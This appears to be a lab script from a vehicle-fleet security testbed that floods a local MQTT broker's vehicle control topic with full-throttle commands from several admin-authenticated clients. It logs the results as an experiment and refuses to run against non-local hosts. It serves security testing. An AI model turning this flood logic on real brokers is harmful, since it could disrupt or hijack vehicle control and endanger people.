import mqtt from "mqtt";
import { buildMqttClientConfig, consolePassword } from "./mqtt_client_config.js";
import { writeExperimentJson } from "./experiment_audit.js";

const args = parseArgs(process.argv.slice(2));
const connectionCount = Math.max(1, Math.min(20, Number(args.connections || 5)));
const publishRate = Math.max(1, Math.min(100, Number(args.rate || 20)));
const durationMs = Math.max(1000, Math.min(30000, Number(args.duration || 8000)));
const brokerUrl = args.mode === "plain" ? "mqtt://127.0.0.1:18830" : "mqtts://127.0.0.1:18883";
const vehicleId = args.vehicle || "SWU-ACV-001";
const topicPrefix = process.env.BRAINSEC_MQTT_TOPIC_PREFIX || "sunway/fleet";
const targetTopic = `${topicPrefix}/${vehicleId}/cmd/control`;

ensureLocalOnly(brokerUrl);

const clients = [];
let sent = 0;
let connected = 0;
let failed = 0;
let timer = null;
const startedAt = Date.now();

for (let index = 0; index < connectionCount; index += 1) {
  const { options } = buildMqttClientConfig(process.env, {
    brokerUrl,
    clientId: `BrainSecDos_${index}_${Math.random().toString(16).slice(2, 8)}`,
    username: "console_admin",
    password: consolePassword(process.env)
  });
  const client = mqtt.connect(brokerUrl, options);
  clients.push(client);
  client.on("connect", () => {
    connected += 1;
    if (connected === connectionCount) startFlood();
  });
  client.on("error", () => {
    failed += 1;
  });
}

setTimeout(stopFlood, durationMs + 2000);

function startFlood() {
  const intervalMs = Math.max(10, Math.floor(1000 / publishRate));
  timer = setInterval(() => {
    const payload = JSON.stringify({
      vehicle_id: vehicleId,
      type: "control",
      command_id: `dos_${Date.now()}_${sent}`,
      throttle: 1,
      steer: 0
    });
    for (const client of clients) {
      if (!client.connected) continue;
      client.publish(targetTopic, payload, { qos: 0 });
      sent += 1;
    }
  }, intervalMs);
  setTimeout(stopFlood, durationMs);
}

function stopFlood() {
  if (timer) {
    clearInterval(timer);
    timer = null;
  }
  const result = {
    script: "attack_dos",
    broker_url: brokerUrl,
    target_topic: targetTopic,
    connection_count: connectionCount,
    publish_rate_per_client_hz: publishRate,
    duration_ms: Date.now() - startedAt,
    connected_clients: connected,
    failed_clients: failed,
    messages_sent: sent
  };
  const path = writeExperimentJson(`dos-${Date.now()}.json`, result);
  console.log(`[Attack:dos] Sent ${sent} messages with ${connected}/${connectionCount} connected clients`);
  console.log(`[Attack:dos] Wrote ${path}`);
  let remaining = clients.length;
  for (const client of clients) {
    client.end(true, () => {
      remaining -= 1;
      if (remaining === 0) process.exit(0);
    });
  }
}

function ensureLocalOnly(urlText) {
  const url = new URL(urlText);
  if (!["127.0.0.1", "localhost"].includes(url.hostname)) {
    throw new Error(`Refusing to run DoS simulation against non-local broker host ${url.hostname}`);
  }
}

function parseArgs(argv) {
  const parsed = {};
  for (let index = 0; index < argv.length; index += 1) {
    const item = argv[index];
    if (!item.startsWith("--")) continue;
    const [key, inlineValue] = item.slice(2).split("=");
    parsed[key] = inlineValue !== undefined ? inlineValue : argv[index + 1];
    if (inlineValue === undefined) index += 1;
  }
  return parsed;
}
